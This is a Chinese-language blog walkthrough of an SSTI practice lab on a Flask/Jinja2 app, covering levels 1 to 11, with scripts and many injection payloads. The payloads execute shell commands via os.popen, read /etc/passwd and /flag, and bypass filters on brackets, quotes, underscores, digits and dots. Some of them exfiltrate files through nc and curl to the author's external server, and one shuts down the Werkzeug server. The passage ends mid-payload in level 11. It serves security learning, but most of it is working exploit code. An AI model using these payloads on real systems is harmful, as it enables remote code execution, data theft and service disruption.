---
title: ssti-labs
author: Potatowo
blog_name: Potatowo
blog_url: https://blog.potatowo.top/
source_url: https://blog.potatowo.top/2023/02/09/ssti-labs
published_at: '2023-02-09'
archived_at: '2027-01-02'
category: 01-web-security
tags:
- WEB
summary: SSTI靶场
license: 版权归原作者所有
content_hash: sha256:ee99f22e1a64c5eca36e856d0a5281ebcaa23e2e411824e834896fda0c84d7b7
---

> **原文标题**：ssti-labs
> **作者 / 博客**：Potatowo（[Potatowo](https://blog.potatowo.top/)）
> **原文链接**：<https://blog.potatowo.top/2023/02/09/ssti-labs>
> **发布日期**：2023-02-09 ｜ **归档日期**：2027-01-02
> **版权声明**：本文归档仅用于网络安全技术学习与防原链接失效备份，版权归原作者所有。如原作者不希望被收录，请提交 Issue，我们将第一时间移除。

---

## ssti_labs

搭建踩的坑：

pip python 还有各种库版本之间的冲突，我pip和python全用的3，python版本是3.8。出现ImportError错误导致无法导入’soft_unicode’模块是由于markupsafe库的版本引起的，在py3.8中markupsafe库中的soft_unicode模块被移除，先升级injja2和markupsafe库到最新版本确保它们和python3.8兼容，`pip install --upgrade jijna2markupsafe`。还有itsdangerous库中的json模块也被移除，同上，`pip install --upgrade itsdangerous`，然后还是不行，是由于flask和itsdangerous版本之间的兼容性问题，将flask和itsdangerous降级到与py3.8兼容的较旧版本`pip install flask==1.1.4 itsdangerous==1.1.0`，成功部署完之后，又遇到问题，运行`python3 app.py`后，显示`* Running on http://127.0.0.1:5001/ (Press CTRL+C to quit)`但是却无法通过公网ip访问到。gpt debug，默认情况下flask只会绑定到回环地址，没法绑定到公网ip，所以无法外部访问，最后一行改成`app.run(host='0.0.0.0',port=5001,debug='True')`，然后就是，千万别用root跑(悲)，不然会被日的很惨(感谢L1ao学长的指出)，当然就算创建新用户跑，也面临着提权被干的风险，所以，最好还是用容器吧，还学了点别的小知识

`kill -9 PID`：强制kill进程

`adduser your_username`：在服务器上创建一个普通用户

`chown your_username:your_username app.py`：将app.py的所有权转移到普通用户

`su - your_username`：用普通用户身份登录

### level1

漏洞存在

![](./images/01.webp)

`__class__`一个对象的类的引用，用于实例化对象，这里是字符串对象，`obj.__class__`返回该对象所属类，对于类本身，`Class.__class__`返回它的元类

![](./images/02.webp)

当前类的基类，这里有三种获取方法，`__base__`(获取直接父类)，`__bases__`(`Class.__bases__`返回Class的元组，包含它的直接父类)，`__mro__`，`__mro__`方法返回一个类的方法解析顺序，其中的类是在方法解析的过程中在寻找父类时需要考虑的类。要注意获取到的对象是多个还是单个，下面使用`__subclasses__()`时要注意的

![](./images/03.webp)

![](./images/04.webp)

![](./images/05.webp)

有这些类继承的方法，我们就可以从任何一个变量(字符串、数组，整型，配置(config)，甚至文件本身(self)等等)，回溯到最顶层基类（`<class'object'>`）中去，再获得到此基类所有实现的类，就可以获得到很多的类和方法了。

`__subclasses__()`方法，直接返回一个类的所有子类列表，我们已经在最顶层基类了，看`<class'object'>`下有哪些子类，很多，SSTI 的主要目的就是从这么多的子类中找出可以利用的类（一般是指读写文件或执行命令的类）加以利用。

![](./images/06.webp)

可通过角标查看

![](./images/07.webp)

，在python2中，子类file类可直接用于读取文件：

编写脚本寻找file类对应角标：

```python
import requests
import html#这里引入了html库是针对本题，运行返回网页内容是html实体，所以人为解码

url = 'http://124.70.99.199:5001/level/1'

for i in range(1,300):
    payload = """{{''.__class__.__base__.__subclasses__()[%s]}}"""%i

    r = requests.post(url,data={"code":payload}).text
    r = html.unescape(r)

    if "file" in r:

        print(i)

#这里假设寻找到file类位于50位
```

```python
{{[].__class__.__base__.__subclasses__()[50]('/etc/passwd').read()}}
```

但是现在基本上都用py3，包括我的靶场，所以有另外一种读文件方式，我们可以用`<class '_frozen_importlib_external.FileLoader'>` 这个类去读取文件。微调脚本：

```python
import requests
import html#这里引入了html库是针对本题，运行返回网页内容是html实体，所以人为解码

url = 'http://124.70.99.199:5001/level/1'

for i in range(1,300):
    payload = """{{''.__class__.__base__.__subclasses__()[%s]}}"""%i

    r = requests.post(url,data={"code":payload}).text
    r = html.unescape(r)

    if "FileLoader" in r:

        print(i)

#这里寻找到file类位于79下标
```

![](./images/08.webp)

`get_data`方法读文件：

```python
{{''.__class__.__bases__[0].__subclasses__()[79]["get_data"](0,"/flag")}}
```

![](./images/09.webp)

玩点更有意思的，getshell

内建函数：

在python解释器启动时，即使没有创建任何变量或函数，无需导入任何模块，有很多函数可以使用，叫做内建函数

```python
#以下是 Python 3.x 版本中的所有内置函数的列表：

abs()
all()
any()
ascii()
bin()
bool()
breakpoint()
bytearray()
bytes()
callable()
chr()
classmethod()
compile()
complex()
delattr()
dict()
dir()
divmod()
enumerate()
eval()####this
exec()####and this
#上面两个能够执行任意python代码，当然也就能导入os库，调用系统命令
filter()
float()
format()
frozenset()
getattr()
globals()
hasattr()
hash()
help()
hex()
id()
input()
int()
isinstance()
issubclass()
iter()
len()
list()
locals()
map()
max()
memoryview()
min()
next()
object()
oct()
open()
ord()
pow()
print()
property()
range()
repr()
reversed()
round()
set()
setattr()
slice()
sorted()
staticmethod()
str()
sum()
super()
tuple()
type()
vars()
zip()
import()
```

`__builtins__`：在python中，`__builtins__`是一个特殊模块，它包含了python内置的所有函数、异常对象。以一个集合的形式查看其引用，`__builtins__` 方法是做为默认初始模块出现的，可用于查看当前所有导入的内建函数。

`__globals__` 是一个函数对象特有的属性，它是一个字典，记录了该函数所在文件中的全局变量的值。当函数被定义时，它会捕获所在文件的全局命名空间（global namespace），包括所有的全局变量。这些全局变量的值会被保存在 `__globals__` 属性所指向的字典中。在 Python 中，每个函数都有一个 `__globals__` 属性，它指向一个字典，包含函数所在文件的全局变量。这使得函数可以在执行时访问其所在文件的全局变量，即使它们定义在函数之外。

`__import__()`：该方法用于动态加载类和函数 。如果一个模块经常变化就可以使用 `__import__()` 来动态载入，就是 `import`。语法：`__import__(模块名)`

`__init__`：构造函数，实例化类时自动调用

有要注意的点：

从上面的内建函数列表可以找到eval和exec这俩函数，

写脚本找有这俩函数的子类：

```python
import requests
import html#这里引入了html库是针对本题，运行返回网页内容是html实体，所以人为解码

url = 'http://124.70.99.199:5003/level/1'

for i in range(0,500):
    payload = """{{''.__class__.__base__.__subclasses__()[%s].__init__.__globals__.__builtins__}}"""%i
    evalClass = """{{''.__class__.__base__.__subclasses__()[%s]}}"""%i
    r = requests.post(url,data={"code":payload}).text
    evalclass_r = requests.post(url,data={"code":evalClass}).text
    r = html.unescape(r)
    evalclass_r = html.unescape(evalclass_r)

    if "eval" in r:

        print(i,end='\n')
        print(evalclass_r)

```

这里符合条件的子类也是相当多

![](./images/10.webp)

相当多，我们随便取个数继续构造payload：

```python
{{''.__class__.__bases__[0].__subclasses__()[399].__init__.__globals__.__builtins__['eval']("__import__('os').popen('whoami').read()")}}
```

后面发现不一定要使用`__builtins__`模块，还可以试试别的模块

```python
# __builtins__
{{().__class__.__base__.__subclasses__()[80].__init__.__globals__.__builtins__['__import__']('os').popen('cat flag').read()}}
# popen
{{().__class__.__base__.__subclasses__()[132].__init__.__globals__['popen']('cat flag').read()}}
# os
{{().__class__.__base__.__subclasses__()[213].__init__.__globals__['os'].popen('cat flag').read()}}
```

![](./images/11.webp)

### level2

被警告了

![](./images/12.webp)

这样又没事

![](./images/13.webp)

这样也可

![](./images/14.webp)

左双括号被ban了

![](./images/15.webp)

```
{% ... %} for Statements

{{ ... }} for Expressions to print to the template output

{# ... #} for Comments not included in the template output

#  ... # for Line Statements
```

jinja2模板语法中可不止`{{}}`，还有`{%%}`，用于插入逻辑控制代码，***其中的代码会在渲染模板时被执行***，

在 Jinja2 模板引擎中，`{%%}` 中的控制结构包括以下几种，和解题没关系的也顺便加下，多学百益无一害：

1. `` {% if ... %}` 和 `{% endif %} ``：条件语句，用于根据条件执行不同的代码块。
2. `` {% for ... %}` 和 `{% endfor %} ``：循环语句，用于遍历一个可迭代对象的元素。
3. `` {% while ... %}` 和 `{% endwhile %} ``：循环语句，用于根据条件循环执行代码块。
4. `{% else %}`：与 if 或 for 配合使用，在没有满足条件或循环结束时执行的代码块。
5. `{% elif ... %}`：与 if 配合使用，用于添加额外的条件分支。
6. `{% set ... %}`：变量赋值语句，用于在模板中定义变量。
7. `` {% macro ... %}` 和 `{% endmacro %} ``：宏定义，用于在模板中定义可复用的代码片段。
8. `` {% call ... %}` 和 `{% endcall %} ``：调用宏，用于调用已定义的宏。
9. `` {% block ... %}` 和 `{% endblock %} ``：块定义，用于在模板继承中重写内容。
10. `{% extends ... %}`：模板继承，用于继承其他模板，并重写其中的块内容。
11. `{%include ... %}`：引入外部模板

陌生的那些用一个例子说明：

```
<!DOCTYPE html>
<html>
<head>
    <title>{{ title }}</title>
</head>
<body>
    {% if user %}
        <h1>Hello, {{ user }}!</h1>
    {% else %}
        <h1>Hello, Guest!</h1>
    {% endif %}

    {% macro format_name(first, last) %}
        {{ first }} {{ last }}
    {% endmacro %}

    <p>Full Name: {{ format_name('John', 'Doe') }}</p>

    {% macro greet(name) %}
    	<h1>Hello,{{name}}!</h1>
    {%endmacro%}

    {% call greet('Jhon') %}
    {% call greet('Alice') %}

    {% block content %}
        <p>This is the default content.</p>
    {% endblock %}

    {% include 'footer.html' %}
</body>
</html>
```

while，set:

```
<!DOCTYPE html>
<html>
<head>
    <title>While Loop Example</title>
</head>
<body>
    {% set counter = 1 %}
    <ul>
        {% while counter <= 5 %}
            <li>Item {{ counter }}</li>
            {% set counter = counter + 1 %}<!--注意这里要用set-->
        {% endwhile %}
    </ul>
</body>
</html>
```

最后构造payload，

```
/*逻辑语句会执行，但是不输出，因此需要回带到自己vps*/
{%if (''.__class__.__bases__[0].__subclasses__()[399].__init__.__globals__.__builtins__['eval']("__import__('os').popen('cat /etc/passwd|nc 124.70.99.199 7890').read()"))%}{%endif%}//nc实现回带
{%if (''.__class__.__bases__[0].__subclasses__()[399].__init__.__globals__.__builtins__['eval']("__import__('os').popen('curl http://124.70.99.199:7890/?`cat /etc/passwd`').read()"))%}{%endif%}//curl实现回带

{%for i in (''.__class__.__bases__[0].__subclasses__()[399].__init__.__globals__.__builtins__['eval']("__import__('os').popen('cat /etc/passwd|nc 124.70.99.199 7890').read()"))%}{%endfor%}//curl实现同上

/*感觉可能的实现方式都试了一遍，最后发现set也可*/
{%set a = (''.__class__.__bases__[0].__subclasses__()[399].__init__.__globals__.__builtins__['eval']("__import__('os').popen('cat /etc/passwd|nc 124.70.99.199 7890').read()"))%}
```

看别人博客时发现print居然也能写进来诶，自己想了想，既然能够执行为啥不能用print呢，

```
{%print(''.__class__.__bases__[0].__subclasses__()[399].__init__.__globals__.__builtins__['eval']("__import__('os').popen('cat /etc/passwd').read()"))%}
```

![](./images/16.webp)

### level3

emmm，上面出了点小趣事，涉及到jinja2的渲染语句还是都打上代码块吧呜呜（，传博客的时候发现报错

![](./images/17.webp)

，小问题，都打上代码块就好了

输入1，

![](./images/18.webp)

![](./images/19.webp)

只会显示语法正确与否，不会回显，那好办，上一题回带vps的payload直接拿下来用，

payload：

```
{%if (''.__class__.__bases__[0].__subclasses__()[399].__init__.__globals__.__builtins__['eval']("__import__('os').popen('cat /etc/passwd|nc 124.70.99.199 7890').read()"))%}{%endif%}
```

![](./images/20.webp)

还看到了别人的姿势，

![](./images/21.webp)

```
{% for i in ''.__class__.__mro__[-1].__subclasses__() %}{% if i.__name__=='Popen' %}{{ i.__init__.__globals__['os'].popen('cat /etc/passwd|nc 124.70.99.199 7890').read()}}{% endif %}{% endfor %}
```

### level4

中括号被过滤了，[查Jinja官方文档](https://jinja.palletsprojects.com/en/3.1.x/templates/#variables)，variable开头就直接说了

![](./images/22.webp)

你可以使用点（ `.` ）来访问变量的属性，作为替代，也可以使用所谓的“下标”语 法（`[]`），如果点被过滤，可以用中括号绕过。

中括号被过滤了呢，这里的代码写出了一种特殊的方法`__getitem__`，用于获取foo中的item

![](./images/23.webp)

我们可以用`__getitem__()`来获取字典中的键值，看了别人的博客，知道pop()方法也可以取键值，但是会删除键，不到万不得已不要用

payload：

```
{{''.__class__.__base__.__subclasses__().__getitem__(399).__init__.__globals__.__builtins__.__getitem__("__import__")('os').popen('cat /etc/passwd').read()}}

{{''.__class__.__base__.__subclasses__().pop(399).__init__.__globals__.__builtins__.pop("__import__")('os').popen('cat /etc/passwd').read()}}

{{''.__class__.__base__.__subclasses__().__getitem__(399).__init__.__globals__.get('__builtins__').__getitem__("__import__")('os').popen('cat /etc/passwd').read()}} ##get()返回指定键的值，如果值不在字典中返回default值

{{''.__class__.__base__.__subclasses__().__getitem__(399).__init__.__globals__.setdefault('__builtins__').__getitem__("__import__")('os').popen('cat /etc/passwd').read()}}  ##setdefault(),和get()类似, 但如果键不存在于字典中，将会添加键并将值设为default
```

### level5

单双引号被过滤

![](./images/24.webp)

这个是真不会，去网上找别人的题解

引号过滤有主要两种绕过方式：

```
#方法一：request对象(jinja2)
{{1.__class__.__base__.__subclasses__()[64].__init__.__globals__.__builtins__[request.args.arg1](request.args.arg2).popen(request.args.arg3).read()}}
#然后GET传递a，b，c参数用于替代引号内的几样字符串
#?a=__import__&b=os&c=cat /etc/passwd
```

![](./images/25.webp)

`request.values`返回无论是GET还是POST请求的参数，当然flak框架内支持`request.form`用于传递post参数

![](./images/26.webp)

![](./images/27.webp)

cookie中传参也可以

![](./images/28.webp)

举一反三，看到别人的博客cookie可以塞，ua头里是不是也可以塞？去学了下jinja2获取ua头的方式(用法`request.user_agent.string`获取用户完整的ua字符串，`request.user_agent.browser`获取浏览器信息，`request.user_agent.platform`获取操作系统信息)，还真行

![](./images/29.webp)

那自己创一个请求头也可以喽？还真行，真有意思

![](./images/30.webp)

第二种方法，chr方法的利用，与python的chr()函数类似，用于将unicode编码转为对应字符，因为我们没法直接使用chr函数，所以需要通过`__builtins__`找到他，然后在`{%%}`中设置变量

```python
import requests
import html#这里引入了html库是针对本题，运行返回网页内容是html实体，所以人为解码

url = 'http://124.70.99.199:5003/level/1'

for i in range(0,500):
    payload = """{{''.__class__.__base__.__subclasses__().__getitem__(%s).__init__.__globals__.__builtins__}}"""%i
    evalClass = """{{''.__class__.__base__.__subclasses__().__getitem__(%s)}}"""%i
    r = requests.post(url,data={"code":payload}).text
    evalclass_r = requests.post(url,data={"code":evalClass}).text
    r = html.unescape(r)
    evalclass_r = html.unescape(evalclass_r)

    if "chr" in r:

        print(i,end='\n')
        print(evalclass_r)

  #找到chr在第64个子类里
```

`{{chr(65)}}`将渲染为‘A’，如下图

![](./images/31.webp)

%2b(‘+’)用于连接两个字符

```
{%set chr=1.__class__.__base__.__subclasses__()[64].__init__.__globals__.__builtins__.chr%}{{1.__class__.__base__.__subclasses__()[64].__init__.__globals__.__builtins__[chr(95)%2bchr(95)%2bchr(105)%2bchr(109)%2bchr(112)%2bchr(111)%2bchr(114)%2bchr(116)%2bchr(95)%2bchr(95)](chr(111)%2bchr(115)).popen(chr(108)%2bchr(115)).read()}}
#等价于
{%set chr=1.__class__.__base__.__subclasses__()[64].__init__.__globals__.__builtins__.chr%}{{1.__class__.__base__.__subclasses__()[64].__init__.__globals__.__builtins__['__import__']('os').popen('cat /etc/passwd').read()}}
#这里一定注意import两端的下划线呜呜呜呜，忘记了这个模块有下划线，然后又是全都是ascii码好久都没发现
```

![](./images/32.webp)

这样挨个对ascii码太麻烦了，写个python脚本

```python
str = "cat /etc/passwd"
for index,char in enumerate(str):
    joinchr = '%2b' if index < len(str)-1 else ''
    print("chr({})".format(ord(char)),end=joinchr)

#output:chr(99)%2bchr(97)%2bchr(116)%2bchr(32)%2bchr(47)%2bchr(101)%2bchr(116)%2bchr(99)%2bchr(47)%2bchr(112)%2bchr(97)%2bchr(115)%2bchr(115)%2bchr(119)%2bchr(100)
```

写脚本的时候再学点python新知识,`enumerate()`函数，用于将一个可迭代对象(列表、元组、字符串等)转化为枚举对象，枚举对象可提供迭代对象的元素及其索引，有点像`foreach as`

```python
fruits = ['apple', 'banana', 'orange']
for index, fruit in enumerate(fruits):
    print(f"Index {index}: {fruit}")

#output:Index 0: apple
#Index 1: banana
#Index 2: orange
```

### level6

下划线被过滤了，受上一题的启发，试试request，诶嘿，可行，这里不要用点来取值，用中括号，用点的话逻辑关系全乱了

![](./images/33.webp)

好玩

![](./images/34.webp)

去网上看了看，还有别的绕过姿势，编码绕过

十六进制编码绕过：

对’_’hex编码，是5f，写作转义序列，\x5f

![](./images/35.webp)

一个一个下划线转太麻烦，这里用python脚本

```python
string = "{{''.__class__.__base__.__subclasses__().__getitem__(64).__init__.__globals__.__builtins__}}"

string = string.replace('_',(hex(ord('_'))))
string = string.replace('0x','\\x')

print(string)

#output：{{''.\x5f\x5fclass\x5f\x5f.\x5f\x5fbase\x5f\x5f.\x5f\x5fsubclasses\x5f\x5f().\x5f\x5fgetitem\x5f\x5f(64).\x5f\x5finit\x5f\x5f.\x5f\x5fglobals\x5f\x5f.\x5f\x5fbuiltins\x5f\x5f}}
#再手动把点换为[]，包裹住记的字符串得加引号，只用把名字括起来就行了，函数的小括号在中括号外：{{''["\x5f\x5fclass\x5f\x5f"]["\x5f\x5fbase\x5f\x5f"]["\x5f\x5fsubclasses\x5f\x5f"]()["\x5f\x5fgetitem\x5f\x5f"](64)["\x5f\x5finit\x5f\x5f"]["\x5f\x5fglobals\x5f\x5f"]["\x5f\x5fbuiltins\x5f\x5f"]}}
```

![](./images/36.webp)

payload：

```
{{''["\x5f\x5fclass\x5f\x5f"]["\x5f\x5fbase\x5f\x5f"]["\x5f\x5fsubclasses\x5f\x5f"]()["\x5f\x5fgetitem\x5f\x5f"](64)["\x5f\x5finit\x5f\x5f"]["\x5f\x5fglobals\x5f\x5f"]["\x5f\x5fbuiltins\x5f\x5f"]["\x5f\x5fimport\x5f\x5f"]('os').popen('cat /etc/passwd').read()}}
```

![](./images/37.webp)

ascii编码绕过：

python中：

```python
{num:state}
#num表示格式化字符在参数列表中的索引，不填默认递增
#state表示格式说明符
#%s：字符串格式化。将变量作为字符串显示。
#%d：整数格式化。将变量作为十进制整数显示。
#%f：浮点数格式化。将变量作为浮点数显示。
#%x：十六进制格式化。将整数变量显示为小写十六进制数。
#%X：十六进制格式化。将整数变量显示为大写十六进制数。
#%o：八进制格式化。将整数变量显示为八进制数。
#%c：字符格式化。将整数变量显示为对应的 Unicode 字符。
#%r：原始数据格式化。使用 repr() 函数将变量转换为字符串显示。

#这里我们要利用的就是%c

"{:c}".format(65)=='A'
#因此

"{:c}{:c}{:c}{:c}{:c}{:c}{:c}{:c}{:c}".format(95,95,99,108,97,115,115,95,95)='__class__'
```

![](./images/38.webp)

`format()`过滤器：(适用于中括号和点都被过滤)

![](./images/39.webp)

```
'%c%c%c%c%c%c%c%c%c'|format(95,95,99,108,97,115,115,95,95)=='__class__'
```

`attr()`过滤器：

```
code={{''|attr("{:c}{:c}{:c}{:c}{:c}{:c}{:c}{:c}{:c}".format(95,95,99,108,97,115,115,95,95))|attr("\x5f\x5fbase\x5f\x5f")|attr("\x5f\x5fsubclasses\x5f\x5f")()|attr("\x5f\x5fgetitem\x5f\x5f")(64)|attr("\x5f\x5finit\x5f\x5f")|attr("\x5f\x5fglobals\x5f\x5f")|attr("\x5f\x5fgetitem\x5f\x5f")("\x5f\x5fbuiltins\x5f\x5f")|attr("\x5f\x5fgetitem\x5f\x5f")("\x5f\x5fimport\x5f\x5f")('os')|attr('popen')('cat /etc/passwd')|attr('read')()}}

#取元素时一定要getitem，attr()过滤器用就要一用到底，不能与[],'.'等混用，也可unicode编码(\u005f)
```

![](./images/40.webp)

对于python2`attr()`内也可base64编码，但是我的题目环境是py3，所以无法实现

```
"__class__"==("X19jbGFzc19f").decode("base64")
```

多种方式可以组合来：

```
code={{''|attr(request.form.a)|attr(request.form.b)|attr(request.form.c)()|attr(request.form.d)(64)|attr(request.form.e)|attr(request.form.f)|attr(request.form.d)(request.form.g)|attr(request.form.d)(request.form.h)(request.form.i)}}&a=__class__&b=__base__&c=__subclasses__&d=__getitem__&e=__init__&f=__globals__&g=__builtins__&h=eval&i=__import__('os').popen('cat /etc/passwd').read()
```

![](./images/41.webp)

### level7

点被过滤，前面讲过了，用中括号绕过。几种方式组合一下

payload：

```
code={{''['__class__']['__base__']['__subclasses__']()[64]['__init__']['__globals__']['__builtins__']['__import__']('os')['popen'](request['form']['cmd'])['read']()}}&cmd=cat /etc/passwd
```

![](./images/42.webp)

或者attr()过滤器，或者request对象绕过等等就不多说了

![](./images/43.webp)

### level8

字符串拼接绕过：

payload：

```
code={{''['__clas''s__']['__bas''e__']['__subclas''ses__']()[64]['__ini''t__']['__globa''ls__']['__builtins__']['__import__']('os')['pop''en']('cat /etc/passwd').read()}}
```

![](./images/44.webp)

拼接字符串也可以参考`join()`过滤器

![](./images/45.webp)

![](./images/46.webp)

中括号被ban用`dict()`函数创建字典：`dict(__clas=1,s__=2)|join()`

jinja2中还支持’~’字符连接两个变量：

```
{%set a='__cla' %}{%set b='ss__'%}{{""[a~b]}}
```

![](./images/47.webp)

或者字符串切片反转字符串：

![](./images/48.webp)

反转字符串还可以使用`reverse()`过滤器绕实现

![](./images/49.webp)

`replace()`过滤器：

![](./images/50.webp)

![](./images/51.webp)

`string()`过滤器：将渲染在浏览器的部分转为一个字符串输出；

`select()`过滤器：

![](./images/52.webp)

但是不知道为什么，放到浏览器后会是这样的：

![](./images/53.webp)

但是结合上那个`string()`过滤器，有点东西

能通过下标获取字符，

![](./images/54.webp)

可以再简单点

![](./images/55.webp)

拼个`__class__`看看，字符之间用~连接

![](./images/56.webp)

假如说中括号被过滤了呢？怎么取下标，不慌，这里还有一个过滤器`list()`，能把字符串对象转化成列表对象输出：

![](./images/57.webp)

这样一来就能用`pop()`方法输出字典内容了，当然用不用`list()`过滤器都能用`__getitem__`

![](./images/58.webp)

### level9

数字被过滤了？

不慌，有两个过滤器：

`length()`过滤器：

![](./images/59.webp)

`count()`过滤器：

![](./images/60.webp)

`index()`函数获取数字

![](./images/61.webp)

![](./images/62.webp)

payload：

```
code={{''['__class__']['__base__']['__subclasses__']()['aaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaa'|count()]['__init__']['__globals__']['__builtins__']['__import__']('os').popen(request.form.cmd).read()}}&cmd=cat /etc/passwd
```

![](./images/63.webp)

搞定，学习别人的方法，可以直接通过循环寻找可利用类，不需要数字：

```
{% for i in ''.__class__.__base__.__subclasses__() %}{% if i.__name__=='Popen' %}{{ i.__init__.__globals__.__getitem__('os').popen('cat /etc/passwd').read()}}{% endif %}{% endfor %}
```

实际情况中可以自行选择可利用类，万一popen就被ban了呢？

### level10

把config关掉了

![](./images/64.webp)

学习怎么查看配置的时候发现了一个好玩的：

在request对象中有一个叫做environ的对象，request.environ字典包含和服务器环境相关的对象，其中有一个’werkzeug.server.shutdown’=>shutdown_server()的方法，所以当我们注入`code={{request.environ['werkzeug.server.shutdown']()}}`时

![](./images/65.webp)

叮咚，程序停了

![](./images/66.png)

还发现某些情况下也可以不用那么麻烦地向前回溯到基类，再往下找可利用类和方法，一些内置的对象和函数

```
code={{url_for.__globals__.__builtins__['__import__']('os').popen('cat /etc/passwd').read()}}
code={{get_flashed_messages.__globals__.__builtins__['__import__']('os').popen('cat /etc/passwd').read()}}
code={{request.__init__.__globals__['__builtins__']['open']('/etc/passwd').read()}}
code={{url_for.__globals__.__builtins__.__import__('os').system('ls')}}
```

学会了不用`__globals__`的注入姿势：

```
#warnings.catch_warnings类内部定义了_module=sys.modules['warnings']，而warnings模块含有__builtins__，如果可以找到warnings.catch_warnings类,则可以不使用__globals__

code={{''.__class__.__base__.__subclasses__()[157]()._module.__builtins__.__import__('os').popen('cat /etc/passwd').read()}}
```

![](./images/67.webp)

还发现了过滤了class的话可以用dict直接跳过获取对象类的步骤：

![](./images/68.webp)

最后总算找到了[一篇文章](https://xz.aliyun.com/t/8029)，对于ssti的讲解还是比较到位的

如果过滤了config，又需要查config：

```
{{get_flashed_messages.__globals__['current_app'].config}}
```

![](./images/69.webp)

自己试了别的，发现url_for也可以，flask内置了这两个函数，

### level11

![](./images/70.webp)

过滤了挺多东西的，点和中括号都被过滤了就得考虑`attr()`过滤器了，引号和request也被过滤了，那就拼字符，点被过滤所以chr的路暂时行不通(其实也不是不行就是很麻烦)，上面讲到过`select()`和`string()`还有`list()`过滤器

```
{{1|select|string|list}}
```

![](./images/71.webp)

考虑到attr()过滤器里面包含的是字符串，那就先拼个pop出来：

```
{%set pop=dict(pop=a)|join()%}{{(1|select|string|list)|attr(pop)(0)}}
```

都做到这了，有了新的想法，为啥那么麻烦一个一个字符地拼接呢，直接字符串拼起来不就好了

没过滤下划线，那就把下划线设为一个变量，到时候变量与变量用~连接

```
{%set under=dict(_=a)|join()%}{{under}}
```

再拼接关键词：

这里为了减少工作量，我们选择payload原型为：

```
{{url_for.__globals__.__builtins__['__import__']('os').popen('cat /etc/passwd').read()}}
```

需要的引号内的关键字有`__globals__`,`__import__`,`__builtins__`,os,popen,read,cmd，当然选中`__builtins__`属性的话还需要`__getitem__`

```
{%set globals=under~under~dict(globals=a)|join()~under~under%}
{%set builtins=under~under~dict(builtins=a)|join()~under~under%}
{%set getitem=under~under~dict(getitem=a)|join()~under~under%}
{%set import=under~under~dict(import=a)|join()~under~under%}
{%set os=dict(os=a)|join()%}
{%set popen=dict(popen=a)|join()%}
{%set read=dict(read=a)|join()%}
{%set cmd=dict(cmd=a)|join()%}
```

先测试一下：

```
{%set under=dict(_=a)|join()%}
{%set globals=under~under~dict(globals=a)|join()~under~under%}
{%set builtins=under~under~dict(builtins=a)|join()~under~under%}
{%set getitem=under~under~dict(getitem=a)|join()~under~under%}
{%set import=under~under~dict(import=a)|join()~under~under%}
{%set os=dict(os=a)|join()%}
{%set popen=dict(popen=a)|join()%}
{%set read=dict(read=a)|join()%}
{%set cmd=dict(ls=a)|join()%}
{{url_for|attr(globals)|attr(getitem)(builtins)|attr(getitem)(import)(os)|attr(getitem)(popen)(cmd)|attr(read)()}}
```

可以看到已经成功导入os模块了！

![](./images/72.webp)

payload：

```
{%set under=dict(_=a)|join()%}
{%set globals=under~under~dict(globals=a)|join()~under~under%}
{%set builtins=under~under~dict(builtins=a)|join()~under~under%}
{%set getitem=under~under~dict(getitem=a)|join()~under~under%}
{%set import=under~under~dict(import=a)|join()~under~under%}
{%set os=dict(os=a)|join()%}
{%set popen=dict(popen=a)|join()%}
{%set cmd=dict(env=a)|join()%}
{%set read=dict(read=a)|join()%}
{{url_for|attr(globals)|attr(getitem)(builtins)|attr(getitem)(import)(os)|attr(popen)(cmd)|attr(read)()}}
```

![](./images/73.webp)

emmm，停，有点问题，空格咋办，执行命令时难免会碰到空格的吧，当我试着用上面类似的方法构造空格时我失败了

```
{%set space=dict( =a)|join()%}#这种方法不行
```

还是得回到上面select过滤器那里，构造：

```
{%set pop=dict(pop=a)|join()%}{%set space=(1|select|string|list)|attr(pop)(10)%}
```

这样就能构造空格啦

然后就成这样：

```
{%set pop=dict(pop=a)|join()%}
{%set space=(1|select|string|list)|attr(pop)(10)%}
{%set under=dict(_=a)|join()%}
{%set globals=under~under~dict(globals=a)|join()~under~under%}
{%set builtins=under~under~dict(builtins=a)|join()~under~under%}
{%set getitem=under~under~dict(getitem=a)|join()~under~under%}
{%set import=under~under~dict(import=a)|join()~under~under%}
{%set os=dict(os=a)|join()%}
{%set popen=dict(popen=a)|join()%}
{%set cmd=dict(la=a)|join()~space~dict(/=b)|join()%}
{%set read=dict(read=a)|join()%}
{{url_for|attr(globals)|attr(getitem)(builtins)|attr(getitem)(import)(os)|attr(popen)(cmd)|attr(read)()}}
```

啊啊啊啊啊啊还要再pop斜杠，好麻烦。。

浪费那么多时间不如试试request拼接

```
{%set under=dict(_=a)|join()%}
{%set globals=under~under~dict(globals=a)|join()~under~under%}
{%set builtins=under~under~dict(builtins=a)|join()~under~under%}
{%set getitem=under~under~dict(getitem=a)|join()~under~under%}
{%set import=under~under~dict(import=a)|join()~under~under%}
{%set os=dict(os=a)|join()%}
{%set popen=dict(popen=a)|join()%}
{%set read=dict(read=a)|join()%}
{%set req=dict(reques=a,t=b)|join()%}
{%set form=dict(form=a)|join()%}
{%set cmd=dict(cmd=a)|join()%}
{{url_for|attr(globals)|attr(getitem)(builtins)|attr(getitem)(import)(os)|attr(popen)((req|attr(form)|attr(cmd)))|attr(read)()}}&cmd=ls
```

啥啥啥，又踩一个坑，**这样传进去的是”request”字符串而根本不是request对象啊**，那就去找request对象，运气不错，很快就找到了：

![](./images/74.webp)

重新构造，虽然内置request，也就是说可通过`{{request}}`访问，但是注意这里构造的”request”依旧是字符串;

```
{%set under=dict(_=a)|join()%}
{%set globals=under~under~dict(globals=a)|join()~under~under%}
{%set builtins=under~under~dict(builtins=a)|join()~under~under%}
{%set getitem=under~under~dict(getitem=a)|join()~under~under%}
{%set import=under~under~dict(import=a)|join()~under~under%}
{%set os=dict(os=a)|join()%}
{%set popen=dict(popen=a)|join()%}
{%set read=dict(read=a)|join()%}
{%set req=dict(reques=a,t=b)|join()%}
{%set form=dict(form=a)|join()%}
{%set a=dict(a=a)|join()%}
{%set cmd=url_for|attr(globals)|attr(getitem)(req)|attr(form)|attr(getitem)(a)%}
{{url_for|attr(globals)|attr(getitem)(builtins)|attr(getitem)(import)(os)|attr(popen)(cmd)|attr(read)()}}
```

至此，最终payload：

```
code={%set under=dict(_=a)|join()%}
{%set globals=under~under~dict(globals=a)|join()~under~under%}
{%set builtins=under~under~dict(builtins=a)|join()~under~under%}
{%set getitem=under~under~dict(getitem=a)|join()~under~under%}
{%set import=under~under~dict(import=a)|join()~under~under%}
{%set os=dict(os=a)|join()%}
{%set popen=dict(popen=a)|join()%}
{%set read=dict(read=a)|join()%}
